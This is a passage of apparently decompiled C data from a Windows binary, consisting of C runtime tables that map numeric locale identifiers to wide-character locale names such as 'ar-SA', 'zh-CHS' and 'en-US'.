  (void *)0x1009ULL, (void *)&byte_4101d4, (void *)0x100aULL, (void *)&byte_4101e0, (void *)0x100cULL, (void *)&byte_4101ec, (void *)0x101aULL, 
  (void *)&byte_4101f8, (void *)0x103bULL, (void *)&byte_410204, (void *)0x1401ULL, (void *)&byte_410214, (void *)0x1404ULL, (void *)&byte_410220, 
  (void *)0x1407ULL, (void *)&byte_41022c, (void *)0x1409ULL, (void *)&byte_410238, (void *)0x140aULL, (void *)&byte_410244, (void *)0x140cULL, 
  (void *)&byte_410250, (void *)0x141aULL, (void *)&byte_41025c, (void *)0x143bULL, (void *)&byte_410274, (void *)0x1801ULL, (void *)&byte_410284, 
  (void *)0x1809ULL, (void *)&byte_410290, (void *)0x180aULL, (void *)&byte_41029c, (void *)0x180cULL, (void *)&byte_4102a8, (void *)0x181aULL, 
  (void *)&byte_4102b4, (void *)0x183bULL, (void *)&byte_4102cc, (void *)0x1c01ULL, (void *)&byte_4102dc, (void *)0x1c09ULL, (void *)&byte_4102e8, 
  (void *)0x1c0aULL, (void *)&byte_4102f4, (void *)0x1c1aULL, (void *)&byte_410300, (void *)0x1c3bULL, (void *)&byte_410318, (void *)0x2001ULL, 
  (void *)&byte_410328, (void *)0x2009ULL, (void *)&byte_410334, (void *)0x200aULL, (void *)&byte_410340, (void *)0x203bULL, (void *)&byte_41034c, 
  (void *)0x2401ULL, (void *)&byte_41035c, (void *)0x2409ULL, (void *)&byte_410368, (void *)0x240aULL, (void *)&byte_410374, (void *)0x243bULL, 
  (void *)&byte_410380, (void *)0x2801ULL, (void *)&byte_410390, (void *)0x2809ULL, (void *)&byte_41039c, (void *)0x280aULL, (void *)&byte_4103a8, 
  (void *)0x2c01ULL, (void *)&byte_4103b4, (void *)0x2c09ULL, (void *)&byte_4103c0, (void *)0x2c0aULL, (void *)&byte_4103cc, (void *)0x3001ULL, 
  (void *)&byte_4103d8, (void *)0x3009ULL, (void *)&byte_4103e4, (void *)0x300aULL, (void *)&byte_4103f0, (void *)0x3401ULL, (void *)&byte_4103fc, 
  (void *)0x3409ULL, (void *)&byte_410408, (void *)0x340aULL, (void *)&byte_410414, (void *)0x3801ULL, (void *)&byte_410420, (void *)0x380aULL, 
  (void *)&byte_41042c, (void *)0x3c01ULL, (void *)&byte_410438, (void *)0x3c0aULL, (void *)&byte_410444, (void *)0x4001ULL, (void *)&byte_410450, 
  (void *)0x400aULL, (void *)&byte_41045c, (void *)0x440aULL, (void *)&byte_410468, (void *)0x480aULL, (void *)&byte_410474, (void *)0x4c0aULL, 
  (void *)&byte_410480, (void *)0x500aULL, (void *)&byte_41048c, (void *)0x7c04ULL, (void *)&byte_410498, (void *)0x7c1aULL, (void *)&byte_4104a8, 
  (void *)&byte_40fcc0, (void *)0x42ULL, (void *)&byte_40fc10, (void *)0x2cULL, (void *)&byte_4104b0, (void *)0x71ULL, (void *)&byte_40faa8, 0, 
  (void *)&byte_4104bc, (void *)0xd8ULL, (void *)&byte_4104c8, (void *)0xdaULL, (void *)&byte_4104d4, (void *)0xb1ULL, (void *)&byte_4104e0, 
  (void *)0xa0ULL, (void *)&byte_4104ec, (void *)0x8fULL, (void *)&byte_4104f8, (void *)0xcfULL, (void *)&byte_410504, (void *)0xd5ULL, 
  (void *)&byte_410510, (void *)0xd2ULL, (void *)&byte_41051c, (void *)0xa9ULL, (void *)&byte_410528, (void *)0xb9ULL, (void *)&byte_410534, 
  (void *)0xc4ULL, (void *)&byte_410540, (void *)0xdcULL, (void *)&byte_41054c, (void *)0x43ULL, (void *)&byte_410558, (void *)0xccULL, 
  (void *)&byte_410564, (void *)0xbfULL, (void *)&byte_410570, (void *)0xc8ULL, (void *)&byte_40fbf8, (void *)0x29ULL, (void *)&byte_41057c, 
  (void *)0x9bULL, (void *)&byte_410594, (void *)0x6bULL, (void *)&byte_40fbb8, (void *)0x21ULL, (void *)&byte_4105ac, (void *)0x63ULL, 
  (void *)&byte_40fab0, (void *)0x1ULL, (void *)&byte_4105b8, (void *)0x44ULL, (void *)&byte_4105c4, (void *)0x7dULL, (void *)&byte_4105d0, 
  (void *)0xb7ULL, (void *)&byte_40fab8, (void *)0x2ULL, (void *)&byte_4105e8, (void *)0x45ULL, (void *)&byte_40fad0, (void *)0x4ULL, 
  (void *)&byte_4105f4, (void *)0x47ULL, (void *)&byte_410600, (void *)0x87ULL, (void *)&byte_40fad8, (void *)0x5ULL, (void *)&byte_41060c, 
  (void *)0x48ULL, (void *)&byte_40fae0, (void *)0x6ULL, (void *)&byte_410618, (void *)0xa2ULL, (void *)&byte_410624, (void *)0x91ULL, 
  (void *)&byte_410630, (void *)0x49ULL, (void *)&byte_41063c, (void *)0xb3ULL, (void *)&byte_410648, (void *)0xabULL, (void *)&byte_40fcb8, 
  (void *)0x41ULL, (void *)&byte_410654, (void *)0x8bULL, (void *)&byte_40fae8, (void *)0x7ULL, (void *)&byte_410664, (void *)0x4aULL, 
  (void *)&byte_40faf0, (void *)0x8ULL, (void *)&byte_410670, (void *)0xa3ULL, (void *)&byte_41067c, (void *)0xcdULL, (void *)&byte_410688, 
  (void *)0xacULL, (void *)&byte_410694, (void *)0xc9ULL, (void *)&byte_4106a0, (void *)0x92ULL, (void *)&byte_4106ac, (void *)0xbaULL, 
  (void *)&byte_4106b8, (void *)0xc5ULL, (void *)&byte_4106c4, (void *)0xb4ULL, (void *)&byte_4106d0, (void *)0xd6ULL, (void *)&byte_4106dc, 
  (void *)0xd0ULL, (void *)&byte_4106e8, (void *)0x4bULL, (void *)&byte_4106f4, (void *)0xc0ULL, (void *)&byte_410700, (void *)0xd3ULL, 
  (void *)&byte_40faf8, (void *)0x9ULL, (void *)&byte_41070c, (void *)0xd1ULL, (void *)&byte_410718, (void *)0xddULL, (void *)&byte_410724, 
  (void *)0xd7ULL, (void *)&byte_410730, (void *)0xcaULL, (void *)&byte_41073c, (void *)0xb5ULL, (void *)&byte_410748, (void *)0xc1ULL, 
  (void *)&byte_410754, (void *)0xd4ULL, (void *)&byte_410760, (void *)0xa4ULL, (void *)&byte_41076c, (void *)0xadULL, (void *)&byte_410778, 
  (void *)0xdfULL, (void *)&byte_410784, (void *)0x93ULL, (void *)&byte_410790, (void *)0xe0ULL, (void *)&byte_41079c, (void *)0xbbULL, 
  (void *)&byte_4107a8, (void *)0xceULL, (void *)&byte_4107b4, (void *)0xe1ULL, (void *)&byte_4107c0, (void *)0xdbULL, (void *)&byte_4107cc, 
  (void *)0xdeULL, (void *)&byte_4107d8, (void *)0xd9ULL, (void *)&byte_4107e4, (void *)0xc6ULL, (void *)&byte_40fbc8, (void *)0x23ULL, 
  (void *)&byte_4107f0, (void *)0x65ULL, (void *)&byte_40fc00, (void *)0x2aULL, (void *)&byte_4107fc, (void *)0x6cULL, (void *)&byte_40fbe0, 
  (void *)0x26ULL, (void *)&byte_410808, (void *)0x68ULL, (void *)&byte_40fb00, (void *)0xaULL, (void *)&byte_410814, (void *)0x4cULL, 
  (void *)&byte_40fc20, (void *)0x2eULL, (void *)&byte_410820, (void *)0x73ULL, (void *)&byte_40fb08, (void *)0xbULL, (void *)&byte_41082c, 
  (void *)0x94ULL, (void *)&byte_410838, (void *)0xa5ULL, (void *)&byte_410844, (void *)0xaeULL, (void *)&byte_410850, (void *)0x4dULL, 
  (void *)&byte_41085c, (void *)0xb6ULL, (void *)&byte_410868, (void *)0xbcULL, (void *)&byte_40fca0, (void *)0x3eULL, (void *)&byte_410874, 
  (void *)0x88ULL, (void *)&byte_40fc68, (void *)0x37ULL, (void *)&byte_410880, (void *)0x7fULL, (void *)&byte_40fb10, (void *)0xcULL, 
  (void *)&byte_41088c, (void *)0x4eULL, (void *)&byte_40fc28, (void *)0x2fULL, (void *)&byte_410898, (void *)0x74ULL, (void *)&byte_40fb70, 
  (void *)0x18ULL, (void *)&byte_4108a4, (void *)0xafULL, (void *)&byte_4108b0, (void *)0x5aULL, (void *)&byte_40fb18, (void *)0xdULL, 
  (void *)&byte_4108bc, (void *)0x4fULL, (void *)&byte_40fbf0, (void *)0x28ULL, (void *)&byte_4108c8, (void *)0x6aULL, (void *)&byte_40fba8, 
  (void *)0x1fULL, (void *)&byte_4108d4, (void *)0x61ULL, (void *)&byte_40fb20, (void *)0xeULL, (void *)&byte_4108e0, (void *)0x50ULL, 
  (void *)&byte_40fb28, (void *)0xfULL, (void *)&byte_4108ec, (void *)0x95ULL, (void *)&byte_4108f8, (void *)0x51ULL, (void *)&byte_40fb30, 
  (void *)0x10ULL, (void *)&byte_410904, (void *)0x52ULL, (void *)&byte_40fc18, (void *)0x2dULL, (void *)&byte_410910, (void *)0x72ULL, 
  (void *)&byte_40fc38, (void *)0x31ULL, (void *)&byte_41091c, (void *)0x78ULL, (void *)&byte_40fc80, (void *)0x3aULL, (void *)&byte_410928, 
  (void *)0x82ULL, (void *)&byte_40fb38, (void *)0x11ULL, (void *)&byte_40fca8, (void *)0x3fULL, (void *)&byte_410934, (void *)0x89ULL, 
  (void *)&byte_410944, (void *)0x53ULL, (void *)&byte_40fc40, (void *)0x32ULL, (void *)&byte_410950, (void *)0x79ULL, (void *)&byte_40fbd8, 
  (void *)0x25ULL, (void *)&byte_41095c, (void *)0x67ULL, (void *)&byte_40fbd0, (void *)0x24ULL, (void *)&byte_410968, (void *)0x66ULL, 
  (void *)&byte_410974, (void *)0x8eULL, (void *)&byte_40fc08, (void *)0x2bULL, (void *)&byte_410980, (void *)0x6dULL, (void *)&byte_41098c, 
  (void *)0x83ULL, (void *)&byte_40fc98, (void *)0x3dULL, (void *)&byte_410998, (void *)0x86ULL, (void *)&byte_40fc88, (void *)0x3bULL, 
  (void *)&byte_4109a4, (void *)0x84ULL, (void *)&byte_40fc30, (void *)0x30ULL, (void *)&byte_4109b0, (void *)0x9dULL, (void *)&byte_4109bc, 
  (void *)0x77ULL, (void *)&byte_4109c8, (void *)0x75ULL, (void *)&byte_4109d4, (void *)0x55ULL, (void *)&byte_40fb40, (void *)0x12ULL, 
  (void *)&byte_4109e0, (void *)0x96ULL, (void *)&byte_4109ec, (void *)0x54ULL, (void *)&byte_4109f8, (void *)0x97ULL, (void *)&byte_40fb48, 
  (void *)0x13ULL, (void *)&byte_410a04, (void *)0x8dULL, (void *)&byte_40fc60, (void *)0x36ULL, (void *)&byte_410a10, (void *)0x7eULL, 
  (void *)&byte_40fb50, (void *)0x14ULL, (void *)&byte_410a1c, (void *)0x56ULL, (void *)&byte_40fb58, (void *)0x15ULL, (void *)&byte_410a28, 
  (void *)0x57ULL, (void *)&byte_410a34, (void *)0x98ULL, (void *)&byte_410a40, (void *)0x8cULL, (void *)&byte_410a50, (void *)0x9fULL, 
  (void *)&byte_410a60, (void *)0xa8ULL, (void *)&byte_40fb60, (void *)0x16ULL, (void *)&byte_410a70, (void *)0x58ULL, (void *)&byte_40fb68, 
  (void *)0x17ULL, (void *)&byte_410a7c, (void *)0x59ULL, (void *)&byte_40fc90, (void *)0x3cULL, (void *)&byte_410a88, (void *)0x85ULL, 
  (void *)&byte_410a94, (void *)0xa7ULL, (void *)&byte_410aa0, (void *)0x76ULL, (void *)&byte_410aac, (void *)0x9cULL, (void *)&byte_40fb78, 
  (void *)0x19ULL, (void *)&byte_410ab8, (void *)0x5bULL, (void *)&byte_40fbc0, (void *)0x22ULL, (void *)&byte_410ac4, (void *)0x64ULL, 
  (void *)&byte_410ad0, (void *)0xbeULL, (void *)&byte_410ae0, (void *)0xc3ULL, (void *)&byte_410af0, (void *)0xb0ULL, (void *)&byte_410b00, 
  (void *)0xb8ULL, (void *)&byte_410b10, (void *)0xcbULL, (void *)&byte_410b20, (void *)0xc7ULL, (void *)&byte_40fb80, (void *)0x1aULL, 
  (void *)&byte_410b30, (void *)0x5cULL, (void *)&byte_4104a8, (void *)0xe3ULL, (void *)&byte_410b3c, (void *)0xc2ULL, (void *)&byte_410b54, 
  (void *)0xbdULL, (void *)&byte_410b6c, (void *)0xa6ULL, (void *)&byte_410b84, (void *)0x99ULL, (void *)&byte_40fb88, (void *)0x1bULL, 
  (void *)&byte_410b9c, (void *)0x9aULL, (void *)&byte_410ba8, (void *)0x5dULL, (void *)&byte_40fc48, (void *)0x33ULL, (void *)&byte_410bb4, 
  (void *)0x7aULL, (void *)&byte_40fcb0, (void *)0x40ULL, (void *)&byte_410bc0, (void *)0x8aULL, (void *)&byte_40fc70, (void *)0x38ULL, 
  (void *)&byte_410bd0, (void *)0x80ULL, (void *)&byte_40fc78, (void *)0x39ULL, (void *)&byte_410bdc, (void *)0x81ULL, (void *)&byte_40fb90, 
  (void *)0x1cULL, (void *)&byte_410be8, (void *)0x5eULL, (void *)&byte_410bf4, (void *)0x6eULL, (void *)&byte_40fb98, (void *)0x1dULL, 
  (void *)&byte_410c00, (void *)0x5fULL, (void *)&byte_40fc58, (void *)0x35ULL, (void *)&byte_410c0c, (void *)0x7cULL, (void *)&byte_40fbb0, 
  (void *)0x20ULL, (void *)&byte_410c18, (void *)0x62ULL, (void *)&byte_40fba0, (void *)0x1eULL, (void *)&byte_410c24, (void *)0x60ULL, 
  (void *)&byte_40fc50, (void *)0x34ULL, (void *)&byte_410c30, (void *)0x9eULL, (void *)&byte_410c48, (void *)0x7bULL, (void *)&byte_40fbe8, 
  (void *)0x27ULL, (void *)&byte_410c60, (void *)0x69ULL, (void *)&byte_410c6c, (void *)0x6fULL, (void *)&byte_410c78, (void *)0x3ULL, 
  (void *)&byte_410c88, (void *)0xe2ULL, (void *)&byte_410c98, (void *)0x90ULL, (void *)&byte_410ca4, (void *)0xa1ULL, (void *)&byte_410cb0, 
  (void *)0xb2ULL, (void *)&byte_410cbc, (void *)0xaaULL, (void *)&byte_410cc8, (void *)0x46ULL, (void *)&byte_410cd4, (void *)0x70ULL},
  {97, 0, 114},
  {98, 0, 103},
  {99, 0, 97},
  {122, 0, 104, 0, 45, 0, 67, 0, 72, 0, 83},
  {99, 0, 115},
  {100, 0, 97},
  {100, 0, 101},
  {101, 0, 108},
  {101, 0, 110},
  {101, 0, 115},
  {102, 0, 105},
  {102, 0, 114},
  {104, 0, 101},
  {104, 0, 117},
  {105, 0, 115},
  {105, 0, 116},
  {106, 0, 97},
  {107, 0, 111},
  {110, 0, 108},
  {110, 0, 111},
  {112, 0, 108},
  {112, 0, 116},
  {114, 0, 111},
  {114, 0, 117},
  {104, 0, 114},
  {115, 0, 107},
  {115, 0, 113},
  {115, 0, 118},
  {116, 0, 104},
  {116, 0, 114},
  {117, 0, 114},
  {105, 0, 100},
  {117, 0, 107},
  {98, 0, 101},
  {115, 0, 108},
  {101, 0, 116},
  {108, 0, 118},
  {108, 0, 116},
  {102, 0, 97},
  {118, 0, 105},
  {104, 0, 121},
  {97, 0, 122},
  {101, 0, 117},
  {109, 0, 107},
  {97, 0, 102},
  {107, 0, 97},
  {102, 0, 111},
  {104, 0, 105},
  {109, 0, 115},
  {107, 0, 107},
  {107, 0, 121},
  {115, 0, 119},
  {117, 0, 122},
  {116, 0, 116},
  {112, 0, 97},
  {103, 0, 117},
  {116, 0, 97},
  {116, 0, 101},
  {107, 0, 110},
  {109, 0, 114},
  {115, 0, 97},
  {109, 0, 110},
  {103, 0, 108},
  {107, 0, 111, 0, 107},
  {115, 0, 121, 0, 114},
  {100, 0, 105, 0, 118},
  {0},
  {97, 0, 114, 0, 45, 0, 83, 0, 65},
  {98, 0, 103, 0, 45, 0, 66, 0, 71},
  {99, 0, 97, 0, 45, 0, 69, 0, 83},
  {99, 0, 115, 0, 45, 0, 67, 0, 90},
  {100, 0, 97, 0, 45, 0, 68, 0, 75},
  {100, 0, 101, 0, 45, 0, 68, 0, 69},
  {101, 0, 108, 0, 45, 0, 71, 0, 82},
  {102, 0, 105, 0, 45, 0, 70, 0, 73},
  {102, 0, 114, 0, 45, 0, 70, 0, 82},
  {104, 0, 101, 0, 45, 0, 73, 0, 76},
  {104, 0, 117, 0, 45, 0, 72, 0, 85},
  {105, 0, 115, 0, 45, 0, 73, 0, 83},
  {105, 0, 116, 0, 45, 0, 73, 0, 84},
  {110, 0, 108, 0, 45, 0, 78, 0, 76},
  {110, 0, 98, 0, 45, 0, 78, 0, 79},
  {112, 0, 108, 0, 45, 0, 80, 0, 76},
  {112, 0, 116, 0, 45, 0, 66, 0, 82},
  {114, 0, 111, 0, 45, 0, 82, 0, 79},
  {114, 0, 117, 0, 45, 0, 82, 0, 85},
  {104, 0, 114, 0, 45, 0, 72, 0, 82},
  {115, 0, 107, 0, 45, 0, 83, 0, 75},
  {115, 0, 113, 0, 45, 0, 65, 0, 76},
  {115, 0, 118, 0, 45, 0, 83, 0, 69},
  {116, 0, 104, 0, 45, 0, 84, 0, 72},
  {116, 0, 114, 0, 45, 0, 84, 0, 82},
  {117, 0, 114, 0, 45, 0, 80, 0, 75},
  {105, 0, 100, 0, 45, 0, 73, 0, 68},
  {117, 0, 107, 0, 45, 0, 85, 0, 65},
  {98, 0, 101, 0, 45, 0, 66, 0, 89},
  {115, 0, 108, 0, 45, 0, 83, 0, 73},
  {101, 0, 116, 0, 45, 0, 69, 0, 69},
  {108, 0, 118, 0, 45, 0, 76, 0, 86},
  {108, 0, 116, 0, 45, 0, 76, 0, 84},
  {102, 0, 97, 0, 45, 0, 73, 0, 82},
  {118, 0, 105, 0, 45, 0, 86, 0, 78},
  {104, 0, 121, 0, 45, 0, 65, 0, 77},
  {97, 0, 122, 0, 45, 0, 65, 0, 90, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {101, 0, 117, 0, 45, 0, 69, 0, 83},
  {109, 0, 107, 0, 45, 0, 77, 0, 75},
  {116, 0, 110, 0, 45, 0, 90, 0, 65},
  {120, 0, 104, 0, 45, 0, 90, 0, 65},
  {122, 0, 117, 0, 45, 0, 90, 0, 65},
  {97, 0, 102, 0, 45, 0, 90, 0, 65},
  {107, 0, 97, 0, 45, 0, 71, 0, 69},
  {102, 0, 111, 0, 45, 0, 70, 0, 79},
  {104, 0, 105, 0, 45, 0, 73, 0, 78},
  {109, 0, 116, 0, 45, 0, 77, 0, 84},
  {115, 0, 101, 0, 45, 0, 78, 0, 79},
  {109, 0, 115, 0, 45, 0, 77, 0, 89},
  {107, 0, 107, 0, 45, 0, 75, 0, 90},
  {107, 0, 121, 0, 45, 0, 75, 0, 71},
  {115, 0, 119, 0, 45, 0, 75, 0, 69},
  {117, 0, 122, 0, 45, 0, 85, 0, 90, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {116, 0, 116, 0, 45, 0, 82, 0, 85},
  {98, 0, 110, 0, 45, 0, 73, 0, 78},
  {112, 0, 97, 0, 45, 0, 73, 0, 78},
  {103, 0, 117, 0, 45, 0, 73, 0, 78},
  {116, 0, 97, 0, 45, 0, 73, 0, 78},
  {116, 0, 101, 0, 45, 0, 73, 0, 78},
  {107, 0, 110, 0, 45, 0, 73, 0, 78},
  {109, 0, 108, 0, 45, 0, 73, 0, 78},
  {109, 0, 114, 0, 45, 0, 73, 0, 78},
  {115, 0, 97, 0, 45, 0, 73, 0, 78},
  {109, 0, 110, 0, 45, 0, 77, 0, 78},
  {99, 0, 121, 0, 45, 0, 71, 0, 66},
  {103, 0, 108, 0, 45, 0, 69, 0, 83},
  {107, 0, 111, 0, 107, 0, 45, 0, 73, 0, 78},
  {115, 0, 121, 0, 114, 0, 45, 0, 83, 0, 89},
  {100, 0, 105, 0, 118, 0, 45, 0, 77, 0, 86},
  {113, 0, 117, 0, 122, 0, 45, 0, 66, 0, 79},
  {110, 0, 115, 0, 45, 0, 90, 0, 65},
  {109, 0, 105, 0, 45, 0, 78, 0, 90},
  {97, 0, 114, 0, 45, 0, 73, 0, 81},
  {100, 0, 101, 0, 45, 0, 67, 0, 72},
  {101, 0, 110, 0, 45, 0, 71, 0, 66},
  {101, 0, 115, 0, 45, 0, 77, 0, 88},
  {102, 0, 114, 0, 45, 0, 66, 0, 69},
  {105, 0, 116, 0, 45, 0, 67, 0, 72},
  {110, 0, 108, 0, 45, 0, 66, 0, 69},
  {110, 0, 110, 0, 45, 0, 78, 0, 79},
  {112, 0, 116, 0, 45, 0, 80, 0, 84},
  {115, 0, 114, 0, 45, 0, 83, 0, 80, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {115, 0, 118, 0, 45, 0, 70, 0, 73},
  {97, 0, 122, 0, 45, 0, 65, 0, 90, 0, 45, 0, 67, 0, 121, 0, 114, 0, 108},
  {115, 0, 101, 0, 45, 0, 83, 0, 69},
  {109, 0, 115, 0, 45, 0, 66, 0, 78},
  {117, 0, 122, 0, 45, 0, 85, 0, 90, 0, 45, 0, 67, 0, 121, 0, 114, 0, 108},
  {113, 0, 117, 0, 122, 0, 45, 0, 69, 0, 67},
  {97, 0, 114, 0, 45, 0, 69, 0, 71},
  {122, 0, 104, 0, 45, 0, 72, 0, 75},
  {100, 0, 101, 0, 45, 0, 65, 0, 84},
  {101, 0, 110, 0, 45, 0, 65, 0, 85},
  {101, 0, 115, 0, 45, 0, 69, 0, 83},
  {102, 0, 114, 0, 45, 0, 67, 0, 65},
  {115, 0, 114, 0, 45, 0, 83, 0, 80, 0, 45, 0, 67, 0, 121, 0, 114, 0, 108},
  {115, 0, 101, 0, 45, 0, 70, 0, 73},
  {113, 0, 117, 0, 122, 0, 45, 0, 80, 0, 69},
  {97, 0, 114, 0, 45, 0, 76, 0, 89},
  {122, 0, 104, 0, 45, 0, 83, 0, 71},
  {100, 0, 101, 0, 45, 0, 76, 0, 85},
  {101, 0, 110, 0, 45, 0, 67, 0, 65},
  {101, 0, 115, 0, 45, 0, 71, 0, 84},
  {102, 0, 114, 0, 45, 0, 67, 0, 72},
  {104, 0, 114, 0, 45, 0, 66, 0, 65},
  {115, 0, 109, 0, 106, 0, 45, 0, 78, 0, 79},
  {97, 0, 114, 0, 45, 0, 68, 0, 90},
  {122, 0, 104, 0, 45, 0, 77, 0, 79},
  {100, 0, 101, 0, 45, 0, 76, 0, 73},
  {101, 0, 110, 0, 45, 0, 78, 0, 90},
  {101, 0, 115, 0, 45, 0, 67, 0, 82},
  {102, 0, 114, 0, 45, 0, 76, 0, 85},
  {98, 0, 115, 0, 45, 0, 66, 0, 65, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {115, 0, 109, 0, 106, 0, 45, 0, 83, 0, 69},
  {97, 0, 114, 0, 45, 0, 77, 0, 65},
  {101, 0, 110, 0, 45, 0, 73, 0, 69},
  {101, 0, 115, 0, 45, 0, 80, 0, 65},
  {102, 0, 114, 0, 45, 0, 77, 0, 67},
  {115, 0, 114, 0, 45, 0, 66, 0, 65, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {115, 0, 109, 0, 97, 0, 45, 0, 78, 0, 79},
  {97, 0, 114, 0, 45, 0, 84, 0, 78},
  {101, 0, 110, 0, 45, 0, 90, 0, 65},
  {101, 0, 115, 0, 45, 0, 68, 0, 79},
  {115, 0, 114, 0, 45, 0, 66, 0, 65, 0, 45, 0, 67, 0, 121, 0, 114, 0, 108},
  {115, 0, 109, 0, 97, 0, 45, 0, 83, 0, 69},
  {97, 0, 114, 0, 45, 0, 79, 0, 77},
  {101, 0, 110, 0, 45, 0, 74, 0, 77},
  {101, 0, 115, 0, 45, 0, 86, 0, 69},
  {115, 0, 109, 0, 115, 0, 45, 0, 70, 0, 73},
  {97, 0, 114, 0, 45, 0, 89, 0, 69},
  {101, 0, 110, 0, 45, 0, 67, 0, 66},
  {101, 0, 115, 0, 45, 0, 67, 0, 79},
  {115, 0, 109, 0, 110, 0, 45, 0, 70, 0, 73},
  {97, 0, 114, 0, 45, 0, 83, 0, 89},
  {101, 0, 110, 0, 45, 0, 66, 0, 90},
  {101, 0, 115, 0, 45, 0, 80, 0, 69},
  {97, 0, 114, 0, 45, 0, 74, 0, 79},
  {101, 0, 110, 0, 45, 0, 84, 0, 84},
  {101, 0, 115, 0, 45, 0, 65, 0, 82},
  {97, 0, 114, 0, 45, 0, 76, 0, 66},
  {101, 0, 110, 0, 45, 0, 90, 0, 87},
  {101, 0, 115, 0, 45, 0, 69, 0, 67},
  {97, 0, 114, 0, 45, 0, 75, 0, 87},
  {101, 0, 110, 0, 45, 0, 80, 0, 72},
  {101, 0, 115, 0, 45, 0, 67, 0, 76},
  {97, 0, 114, 0, 45, 0, 65, 0, 69},
  {101, 0, 115, 0, 45, 0, 85, 0, 89},
  {97, 0, 114, 0, 45, 0, 66, 0, 72},
  {101, 0, 115, 0, 45, 0, 80, 0, 89},
  {97, 0, 114, 0, 45, 0, 81, 0, 65},
  {101, 0, 115, 0, 45, 0, 66, 0, 79},
  {101, 0, 115, 0, 45, 0, 83, 0, 86},
  {101, 0, 115, 0, 45, 0, 72, 0, 78},
  {101, 0, 115, 0, 45, 0, 78, 0, 73},
  {101, 0, 115, 0, 45, 0, 80, 0, 82},
  {122, 0, 104, 0, 45, 0, 67, 0, 72, 0, 84},
  {115, 0, 114},
  {97, 0, 102, 0, 45, 0, 122, 0, 97},
  {97, 0, 114, 0, 45, 0, 97, 0, 101},
  {97, 0, 114, 0, 45, 0, 98, 0, 104},
  {97, 0, 114, 0, 45, 0, 100, 0, 122},
  {97, 0, 114, 0, 45, 0, 101, 0, 103},
  {97, 0, 114, 0, 45, 0, 105, 0, 113},
  {97, 0, 114, 0, 45, 0, 106, 0, 111},
  {97, 0, 114, 0, 45, 0, 107, 0, 119},
  {97, 0, 114, 0, 45, 0, 108, 0, 98},
  {97, 0, 114, 0, 45, 0, 108, 0, 121},
  {97, 0, 114, 0, 45, 0, 109, 0, 97},
  {97, 0, 114, 0, 45, 0, 111, 0, 109},
  {97, 0, 114, 0, 45, 0, 113, 0, 97},
  {97, 0, 114, 0, 45, 0, 115, 0, 97},
  {97, 0, 114, 0, 45, 0, 115, 0, 121},
  {97, 0, 114, 0, 45, 0, 116, 0, 110},
  {97, 0, 114, 0, 45, 0, 121, 0, 101},
  {97, 0, 122, 0, 45, 0, 97, 0, 122, 0, 45, 0, 99, 0, 121, 0, 114, 0, 108},
  {97, 0, 122, 0, 45, 0, 97, 0, 122, 0, 45, 0, 108, 0, 97, 0, 116, 0, 110},
  {98, 0, 101, 0, 45, 0, 98, 0, 121},
  {98, 0, 103, 0, 45, 0, 98, 0, 103},
  {98, 0, 110, 0, 45, 0, 105, 0, 110},
  {98, 0, 115, 0, 45, 0, 98, 0, 97, 0, 45, 0, 108, 0, 97, 0, 116, 0, 110},
  {99, 0, 97, 0, 45, 0, 101, 0, 115},
  {99, 0, 115, 0, 45, 0, 99, 0, 122},
  {99, 0, 121, 0, 45, 0, 103, 0, 98},
  {100, 0, 97, 0, 45, 0, 100, 0, 107},
  {100, 0, 101, 0, 45, 0, 97, 0, 116},
  {100, 0, 101, 0, 45, 0, 99, 0, 104},
  {100, 0, 101, 0, 45, 0, 100, 0, 101},
  {100, 0, 101, 0, 45, 0, 108, 0, 105},
  {100, 0, 101, 0, 45, 0, 108, 0, 117},
  {100, 0, 105, 0, 118, 0, 45, 0, 109, 0, 118},
  {101, 0, 108, 0, 45, 0, 103, 0, 114},
  {101, 0, 110, 0, 45, 0, 97, 0, 117},
  {101, 0, 110, 0, 45, 0, 98, 0, 122},
  {101, 0, 110, 0, 45, 0, 99, 0, 97},
  {101, 0, 110, 0, 45, 0, 99, 0, 98},
  {101, 0, 110, 0, 45, 0, 103, 0, 98},
  {101, 0, 110, 0, 45, 0, 105, 0, 101},
  {101, 0, 110, 0, 45, 0, 106, 0, 109},
  {101, 0, 110, 0, 45, 0, 110, 0, 122},
  {101, 0, 110, 0, 45, 0, 112, 0, 104},
  {101, 0, 110, 0, 45, 0, 116, 0, 116},
  {101, 0, 110, 0, 45, 0, 117, 0, 115},
  {101, 0, 110, 0, 45, 0, 122, 0, 97},
  {101, 0, 110, 0, 45, 0, 122, 0, 119},
  {101, 0, 115, 0, 45, 0, 97, 0, 114},
  {101, 0, 115, 0, 45, 0, 98, 0, 111},
  {101, 0, 115, 0, 45, 0, 99, 0, 108},
  {101, 0, 115, 0, 45, 0, 99, 0, 111},
  {101, 0, 115, 0, 45, 0, 99, 0, 114},
  {101, 0, 115, 0, 45, 0, 100, 0, 111},
  {101, 0, 115, 0, 45, 0, 101, 0, 99},
  {101, 0, 115, 0, 45, 0, 101, 0, 115},
  {101, 0, 115, 0, 45, 0, 103, 0, 116},
  {101, 0, 115, 0, 45, 0, 104, 0, 110},
  {101, 0, 115, 0, 45, 0, 109, 0, 120},
  {101, 0, 115, 0, 45, 0, 110, 0, 105},
  {101, 0, 115, 0, 45, 0, 112, 0, 97},
  {101, 0, 115, 0, 45, 0, 112, 0, 101},
  {101, 0, 115, 0, 45, 0, 112, 0, 114},
  {101, 0, 115, 0, 45, 0, 112, 0, 121},
  {101, 0, 115, 0, 45, 0, 115, 0, 118},
  {101, 0, 115, 0, 45, 0, 117, 0, 121},
  {101, 0, 115, 0, 45, 0, 118, 0, 101},
  {101, 0, 116, 0, 45, 0, 101, 0, 101},
  {101, 0, 117, 0, 45, 0, 101, 0, 115},
  {102, 0, 97, 0, 45, 0, 105, 0, 114},
  {102, 0, 105, 0, 45, 0, 102, 0, 105},
  {102, 0, 111, 0, 45, 0, 102, 0, 111},
  {102, 0, 114, 0, 45, 0, 98, 0, 101},
  {102, 0, 114, 0, 45, 0, 99, 0, 97},
  {102, 0, 114, 0, 45, 0, 99, 0, 104},
  {102, 0, 114, 0, 45, 0, 102, 0, 114},
  {102, 0, 114, 0, 45, 0, 108, 0, 117},
  {102, 0, 114, 0, 45, 0, 109, 0, 99},
  {103, 0, 108, 0, 45, 0, 101, 0, 115},
  {103, 0, 117, 0, 45, 0, 105, 0, 110},
  {104, 0, 101, 0, 45, 0, 105, 0, 108},
